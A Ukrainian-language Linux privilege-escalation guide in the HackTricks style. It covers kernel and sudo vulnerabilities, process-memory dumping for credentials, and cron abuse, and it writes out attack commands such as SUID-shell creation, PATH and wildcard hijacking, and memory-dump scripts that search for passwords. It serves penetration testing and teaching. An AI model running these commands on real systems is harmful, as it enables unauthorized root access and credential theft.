# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Підвищення привілеїв у Linux

{{#include ../../../banners/hacktricks-training.md}}

Щоб дізнатися більше про загальний контекст та історичні методи переліку даних, перегляньте матеріали g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation і linux-private-i, наведені в джерелах.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Інформація про систему

### <span class="translation-source-anchor" id="os-info"></span>Інформація про ОС

Спершу дізнаймося більше про запущену операційну систему

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Шлях

Якщо **ви маєте права на запис у будь-яку папку зі змінної `PATH`** , то можете перехопити деякі бібліотеки або двійкові файли:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Інформація про змінні середовища

Чи є в змінних середовища цікава інформація, паролі або ключі API?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Експлойти ядра

Перевірте версію ядра та наявність експлойтів, які можна використати для підвищення привілеїв.

У розділі [Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) зібрано випадки локального підвищення привілеїв і посилання на докладніші матеріали про ядро Linux у розділі Binary Exploitation. Перш ніж тестувати приклад, перевірте, чи відповідають йому збірка та конфігурація.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Тут можна знайти хороший список вразливих ядер і деякі вже **скомпільовані експлойти** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) і [експлойти з exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Інші сайти, де можна знайти **скомпільовані експлойти**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Щоб отримати всі вразливі версії ядра з цього сайту, виконайте:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Для пошуку експлойтів ядра можуть стати в пригоді такі інструменти:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (запустіть НА цільовій системі; перевіряє лише експлойти для ядра 2.x)

Завжди **шукайте версію ядра в Google**: можливо, її згадано в описі якогось експлойта — так ви переконаєтеся, що він підходить.

Додаткові методи експлуатації ядра:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Підвищення привілеїв у Linux — ядро Linux <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Версія sudo

З огляду на вразливі версії sudo, наведені в:

```bash
searchsploit sudo
```

За допомогою цієї команди grep можна перевірити, чи є версія sudo вразливою.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

У версіях sudo з гілки upstream **від 1.9.14 до 1.9.17** непривілейовані локальні користувачі можуть підвищити привілеї до root через параметр `--chroot`, коли sudo завантажує `/etc/nsswitch.conf` із каталогу, контрольованого користувачем; upstream виправив це у версії **1.9.17p1**. Перевірте всі виконувані бінарні файли sudo з root-setuid у відповідних шляхах, оскільки `sudo -V` показує лише бінарний файл, вибраний через `PATH`. Пакети дистрибутивів можуть містити перенесене виправлення без зміни рядка версії upstream, тож також перевірте стан пакета від постачальника. Див. [рекомендацію супроводжувача sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Ось [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) для експлуатації цієї [вразливості](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Перш ніж запускати експлойт, переконайтеся, що ваша версія `sudo` вразлива та підтримує функцію `chroot`.  

Докладніше див. в оригінальній [рекомендації щодо вразливості](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Обхід правил sudo на основі хоста (CVE-2025-32462)

У версіях sudo з гілки upstream **від 1.8.8 до 1.9.17** для перевірки правил sudoers на основі хоста може використовуватися **ім’я хоста, задане користувачем** із `sudo -h <host>`, а не **справжнє ім’я хоста**; upstream виправив це у версії **1.9.17p1**. Вибраний хост усе одно має відповідати запису sudoers для цього користувача. Також перевірте перенесені виправлення від постачальника, альтернативні бінарні файли sudo та локальну політику. Див. [рекомендацію супроводжувача sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Вразлива версія sudo
- Правила sudoers для конкретного хоста (хост — не поточне ім’я хоста й не `ALL`)

Приклад шаблону sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Експлуатація шляхом підміни дозволеного хоста:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Якщо під час розпізнавання вибраного імені виникає затримка, перевірте, як це ім’я розпізнається на хості. Сам факт наявності імені в журналі або файлі конфігурації не означає, що його можна розпізнати, а для зміни `/etc/hosts` зазвичай потрібен привілейований доступ на запис.

#### sudo < v1.8.28

Цей [обхід обмеження UID у Runas](https://ubuntu.com/security/CVE-2019-14287) upstream вимагає наявності ефективного правила sudo, яке дозволяє виконання команди від імені будь-якого користувача `ALL`, крім root, наприклад `(ALL, !root) /bin/bash`. Користувач також має мати дозвіл на використання цього правила, включно з будь-якими вимогами автентифікації. Перевірте рекомендації щодо встановленого пакета: постачальники переносили виправлення до випусків, у яких відображена версія upstream досі нижча за 1.8.28. Правило `!root` або сама лише стара версія не підтверджують наявність вразливості. Не перевіряйте привілейовану команду під час пасивного збору інформації.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Перевірка підпису dmesg не вдалася

Перегляньте **бокс smasher2 на HTB** , щоб побачити **приклад** того, як можна використати цю вразливість

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Додаткова розвідка системи

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Перевірте можливі механізми захисту

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Вихід із контейнера

Якщо ви перебуваєте всередині контейнера, почніть із наведеного нижче розділу про безпеку контейнерів, а потім перейдіть до сторінок про зловживання, специфічні для середовища виконання:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Диски

Перевірте, **що змонтовано, а що — ні**, де й навіщо. Якщо щось не змонтовано, спробуйте змонтувати це й перевірити, чи немає там приватної інформації

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Корисне програмне забезпечення

Перевірте наявність корисних виконуваних файлів

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Також перевірте, чи **встановлено якийсь компілятор**. Це корисно, якщо вам потрібно скористатися експлойтом ядра, оскільки його рекомендовано компілювати на машині, де ви збираєтеся його використовувати (або на подібній машині)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Встановлене вразливе програмне забезпечення

Перевірте **версії встановлених пакетів і служб**. Можливо, є стара версія Nagios (наприклад), яку можна використати для підвищення привілеїв…\
Рекомендується вручну перевіряти версії найбільш підозрілого встановленого програмного забезпечення.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Якщо ви маєте доступ до машини через SSH, можна також скористатися **OpenVAS** , щоб перевірити, чи встановлено на машині застаріле та вразливе програмне забезпечення.

> [!NOTE] > _Зверніть увагу, що ці команди покажуть багато інформації, більшість якої буде марною. Тому рекомендується скористатися такими програмами, як OpenVAS, або подібними, які перевірять, чи вразлива версія будь-якого встановленого програмного забезпечення до відомих експлойтів_

## <span class="translation-source-anchor" id="processes"></span>Процеси

Перевірте, **які процеси** виконуються, і з’ясуйте, чи має якийсь процес **більше привілеїв, ніж потрібно** (наприклад, Tomcat, запущений від root?)

```bash
ps aux
ps -ef
top -n 1
```

Завжди перевіряйте, чи не запущено [**налагоджувачі Electron/CEF/Chromium** — їх можна використати для підвищення привілеїв](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** виявляє їх, перевіряючи параметр `--inspect` у командному рядку процесу.\
Також **перевірте свої права доступу до бінарних файлів процесів** — можливо, ви зможете перезаписати чийсь файл.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Ланцюжки батьківських і дочірніх процесів різних користувачів

Дочірній процес, запущений від імені **іншого користувача** , ніж його батьківський процес, не обов’язково є шкідливим, але це корисний **сигнал для первинного аналізу**. Деякі переходи очікувані (`root` запускає службового користувача, менеджери входу створюють процеси сеансу), але незвичні ланцюжки можуть виявити обгортки, допоміжні засоби налагодження, механізми закріплення або слабкі межі довіри під час виконання.

Короткий огляд:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Якщо виявите несподіваний ланцюжок, перевірте командний рядок батьківського процесу та всі файли, що впливають на його поведінку (`config`, `EnvironmentFile`, допоміжні скрипти, робочий каталог, аргументи, доступні для запису). У кількох реальних сценаріях підвищення привілеїв сам дочірній процес не можна було змінити, але можна було змінити **конфігурацію, контрольовану батьківським процесом** або ланцюжок допоміжних засобів.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Видалені виконувані файли та файли, відкриті до видалення

Артефакти середовища виконання часто залишаються доступними **після видалення**. Це корисно як для підвищення привілеїв, так і для відновлення доказів із процесу, у якому вже відкрито конфіденційні файли.

Перевірте, чи є видалені виконувані файли:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Якщо `/proc/<PID>/exe` вказує на `(deleted)`, процес і далі виконує старий образ бінарного файла з пам’яті. Це вагома підстава для перевірки, оскільки:

- видалений виконуваний файл може містити цікаві рядки або облікові дані
- запущений процес усе ще може надавати доступ до корисних дескрипторів файлів
- видалений привілейований бінарний файл може свідчити про нещодавнє втручання або спробу приховати сліди

Зберіть список відкритих, але видалених файлів у системі:

```bash
lsof +L1
```

Якщо знайдете цікавий дескриптор, відновіть файл безпосередньо:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Це особливо корисно, коли процес усе ще має відкритий видалений файл із секретом, скрипт, експорт бази даних або файл із прапорцем.

### <span class="translation-source-anchor" id="process-monitoring"></span>Моніторинг процесів

Для моніторингу процесів можна використовувати такі інструменти, як [**pspy**](https://github.com/DominicBreuker/pspy). Це може бути дуже корисним для виявлення вразливих процесів, які часто запускаються або запускаються за виконання певного набору умов.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon із sudo

[ProcMon для Linux](https://github.com/microsoft/ProcMon-for-Linux) може відстежувати вибрані процеси та системні виклики й зберігати трасування у форматі SQLite. Якщо `sudo -l` дозволяє запускати команду `procmon` з необмеженими правами root, подумайте, чи не може вона спостерігати за введенням або виведенням даних процесу іншого користувача. Цей дозвіл лише підказує, що варто перевірити: важливі підтримка трасувальника, чинна політика та активність відповідного процесу. Файли трасування можуть містити секрети, тому уважно перевіряйте авторизовані експорти й не збирайте дані сторонніх процесів.

### <span class="translation-source-anchor" id="process-memory"></span>Пам’ять процесу

Деякі служби сервера зберігають **облікові дані у відкритому вигляді в пам’яті**.\
Зазвичай для читання пам’яті процесів, що належать іншим користувачам, потрібні **права root** , тому це зазвичай корисніше, коли ви вже маєте права root і хочете знайти більше облікових даних.\
Однак пам’ятайте, що **як звичайний користувач ви можете читати пам’ять власних процесів**.

> [!WARNING]
> Зверніть увагу, що нині більшість машин **за замовчуванням не дозволяють ptrace** , а це означає, що ви не можете дампити інші процеси, які належать вашому непривілейованому користувачеві.
>
> Файл _**/proc/sys/kernel/yama/ptrace_scope**_ визначає доступність ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: можна налагоджувати всі процеси, якщо вони мають однаковий uid. Саме так ptrace працював раніше.
> - **kernel.yama.ptrace_scope = 1**: можна налагоджувати лише батьківський процес.
> - **kernel.yama.ptrace_scope = 2**: ptrace може використовувати лише адміністратор, оскільки для цього потрібна можливість CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: жоден процес не можна трасувати за допомогою ptrace. Після встановлення цього значення для повторного ввімкнення ptrace потрібно перезавантажити систему.

Процес із тим самим UID, який на короткий час розблоковує сховище паролів, може становити окрему межу захисту облікових даних. Якщо трасування дозволене, активний процес, для якого дозволено створення дампа, може розкрити пароль сховища через системні виклики введення або пам’ять, хоча сам зашифрований файл сховища залишається захищеним. `ptrace_scope=0` — лише одна з необхідних умов: також мають значення відповідність облікових даних, можливість створення дампа цільового процесу, інші модулі безпеки Linux і час життя процесу. Щоб запис зі сховища став обліковими даними для входу в Unix від імені root, потрібно окремо перевірити повторне використання облікових даних. Під час звичайного переліку слід повідомляти про політику та потенційні шляхи до процесів або сховищ, а не перехоплювати введення чи виводити секрети. Див. [документацію ядра щодо Yama](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) та [перевірки доступу ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Якщо у вас є доступ до пам’яті служби FTP (наприклад), ви можете отримати купу (Heap) і шукати в ній облікові дані.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Скрипт GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps і /proc/$pid/mem

Для заданого ідентифікатора процесу **maps показує, як пам’ять відображено у віртуальному адресному** просторі цього процесу; також у файлі вказано **права доступу для кожної відображеної області**. Псевдофайл **mem** **надає доступ до самої пам’яті процесу**. З файлу **maps** ми дізнаємося, які **області пам’яті доступні для читання** , а також їхні зміщення. Ми використовуємо цю інформацію, щоб **перейти до потрібних позицій у файлі mem і вивантажити всі області, доступні для читання** , у файл.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` надає доступ до **фізичної** пам’яті системи, а не до віртуальної пам’яті. До простору віртуальних адрес ядра можна отримати доступ за допомогою /dev/kmem.\
Зазвичай `/dev/mem` доступний лише для читання користувачам **root** і групі **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump для Linux

ProcDump — це переосмислення для Linux класичного інструмента ProcDump із набору Sysinternals для Windows. Завантажте його тут: [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Інструменти

Щоб створити дамп пам’яті процесу, можна скористатися:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) — \_можна вручну прибрати вимогу root і створити дамп процесу, яким володієте ви
- Скрипт A.5 із [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (потрібен root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Облікові дані з пам’яті процесу

#### <span class="translation-source-anchor" id="manual-example"></span>Приклад вручну

Якщо ви виявили, що процес автентифікатора запущено:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Можна створити дамп процесу (див. попередні розділи, де описано різні способи створення дампу пам’яті процесу) і пошукати в пам’яті облікові дані:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Інструмент [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) **викрадатиме облікові дані у відкритому вигляді з пам’яті** та з деяких **відомих файлів**. Для коректної роботи йому потрібні права root.

| Функція                                           | Назва процесу         |
| ------------------------------------------------- | -------------------- |
| Пароль GDM (робочий стіл Kali, робочий стіл Debian)       | gdm-password         |
| Зв’язка ключів Gnome (робочий стіл Ubuntu, робочий стіл ArchLinux) | демон GNOME Keyring |
| LightDM (робочий стіл Ubuntu)                          | lightdm              |
| VSFTPd (активні FTP-з’єднання)                   | vsftpd               |
| Apache2 (активні сеанси HTTP Basic Auth)         | apache2              |
| OpenSSH (активні сеанси SSH — використання sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Регулярні вирази пошуку/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Заплановані завдання/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Інтерфейс Crontab UI (alseambusher), запущений від root — підвищення привілеїв через вебпланувальник

Якщо вебпанель «Crontab UI» (alseambusher/crontab-ui) запущена від root і прив’язана лише до loopback-інтерфейсу, до неї все одно можна підключитися через локальне перенаправлення портів SSH і створити привілейоване завдання для підвищення прав.<sup>[[1]](#references)[[4]](#references)</sup>

Типовий ланцюжок
- Визначте порт, доступний лише через loopback (наприклад, 127.0.0.1:8000), і realm Basic Auth за допомогою `ss -ntlp` / `curl -v localhost:8000`
- Знайдіть облікові дані в операційних артефактах:
  - Резервні копії/скрипти з `zip -P <password>`
  - модуль systemd, що розкриває `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Створіть тунель і увійдіть:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Створіть завдання з високими привілеями та запустіть його негайно (створює SUID-оболонку):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Скористайтеся нею:
```bash
/tmp/rootshell -p   # root shell
```

Захист
- Не запускайте Crontab UI від root; використовуйте окремого користувача з мінімальними дозволами
- Прив’яжіть до localhost і додатково обмежте доступ за допомогою брандмауера/VPN; не використовуйте паролі повторно
- Не зберігайте секрети у файлах модулів; використовуйте сховища секретів або EnvironmentFile, доступний лише root
- Увімкніть аудит/журналювання запусків завдань на вимогу

Перевірте, чи є вразливим якесь заплановане завдання. Можливо, ви зможете скористатися скриптом, який запускається від root (вразливість із шаблоном підстановки? Можна змінити файли, якими користується root? Використати символічні посилання? Створити певні файли в каталозі, яким користується root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Якщо використовується `run-parts`, перевірте, які назви справді запускатимуться:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Це допомагає уникнути хибнопозитивних результатів. Каталог періодичних завдань із правом запису стане в пригоді, лише якщо ім’я вашого корисного навантаження відповідає локальним правилам `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Шлях Cron

Наприклад, у _/etc/crontab_ можна знайти PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Зверніть увагу, що користувач «user» має права на запис у /home/user_)

Якщо в цьому crontab користувач root спробує виконати команду або скрипт, не задавши шлях. Наприклад: _\* \* \* \* root overwrite.sh_\
Тоді можна отримати оболонку root за допомогою:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron: використання скрипту з шаблоном підстановки (впровадження через шаблон підстановки)

Якщо скрипт виконується від імені root і містить «\*» у команді, це можна використати, щоб спричинити неочікувані наслідки (наприклад, підвищити привілеї). Приклад:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Якщо перед шаблоном підстановки вказано шлях, наприклад** _**/some/path/\***_ **, це не вразливо (навіть** _./\*_ **не є).**

На цій сторінці наведено інші прийоми експлуатації шаблонів підстановки:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Впровадження в арифметичне розширення Bash у засобах аналізу журналів cron

Арифметичні вирази Bash можуть інтерпретувати недовірений текст як вираз. У вразливих контекстах Bash індекс масиву всередині такого виразу може виконати підстановку команди. Якщо привілейований процес cron або засіб аналізу передає контрольований зловмисником текст журналу в таке арифметичне порівняння, підстановка може виконатися з ідентифікатором цього процесу.<sup>[[22]](#references)</sup> Це залежить від конкретного виразу Bash і версії; сам по собі простий рядок `$(...)0` у розгорнутій змінній не є надійним доказом повторної інтерпретації.

Вхідні дані також можуть надходити з метаданих файлу або іншого поля, зчитаного з розташування, доступного для запису користувачам. Наприклад, привілейований скрипт очищення, який зчитує тег зображення `Producer` і порівнює його за допомогою `[[ "$producer" -eq "expected" ]]`, виконує арифметичне порівняння, навіть якщо змінну взято в лапки. Перевірте, від імені якого користувача запускається заплановане завдання, які файли можуть містити цей тег, які перетворення виконуються до порівняння та точну поведінку Bash. Для текстових міток використовуйте порівняння рядків; для чисел перевіряйте, що вхідні дані містять лише десяткові цифри, перш ніж виконувати арифметичні операції. Див. [правила арифметики Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Типовий вразливий шаблон:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Безпечна локальна перевірка поведінки механізму індексування масиву (без привілейованого процесу чи змін у файлах):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Перевірте фактичний скрипт запланованого завдання та буквальний шлях до вхідних даних, які він відкриває. Навіть якщо сам файл журналу недоступний для запису, користувач, який може записувати в батьківський каталог без sticky-біта та переходити до нього, може замінити запис каталогу; команда `namei -l` допоможе розрізнити ці дозволи. Інший доступний для запису шлях до журналу, недоступний для читання планувальник або засіб аналізу, який ніколи не обробляє це поле як арифметичний вираз Bash, не підтверджують наявність цього вектора.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Перезапис скрипту cron і символічне посилання

Якщо ви **можете змінити скрипт cron** , який запускається від імені root, ви дуже легко можете отримати командну оболонку:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Якщо скрипт, який запускається від імені root, використовує **каталог, до якого ви маєте повний доступ**, можливо, варто видалити цю папку й **створити символічне посилання на іншу папку** , у якій міститься скрипт під вашим контролем

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Перевірка символічних посилань і безпечніша робота з файлами

Під час перевірки привілейованих скриптів і бінарних файлів, які читають файли або записують у них за шляхом, перевірте, як вони працюють із посиланнями:

- `stat()` переходить за символічним посиланням і повертає метадані цільового об’єкта.
- `lstat()` повертає метадані самого посилання.
- `readlink -f` і `namei -l` допомагають визначити кінцеву ціль і показують дозволи для кожного компонента шляху.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Для захисників і розробників безпечніші підходи для захисту від маніпуляцій із символічними посиланнями передбачають:

- `O_EXCL` разом із `O_CREAT`: завершити операцію помилкою, якщо шлях уже існує (блокує посилання або файли, заздалегідь створені зловмисником).
- `openat()`: виконувати операції відносно дескриптора файлу довіреного каталогу.
- `mkstemp()`: атомарно створювати тимчасові файли із захищеними дозволами.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Бінарні файли cron із власним підписом і доступним для запису корисним навантаженням
Звичайний користувач, який може записувати саме той бінарний файл, що запускається завданням cron від імені root, може подолати межу привілеїв, але перевірка власного підпису може відхилити непідписану заміну. У задокументованому випадку ELF-файл, що належав root, мав режим `0760`, що дозволяло учаснику його групи записувати в нього, а власнику root — виконувати його. У видимій трасі процесів було показано, що `objcopy` витягує `.text_sig` перед запуском бінарного файлу завданням; повний скрипт перевірки прочитати не вдалося.<sup>[[2]](#references)</sup>

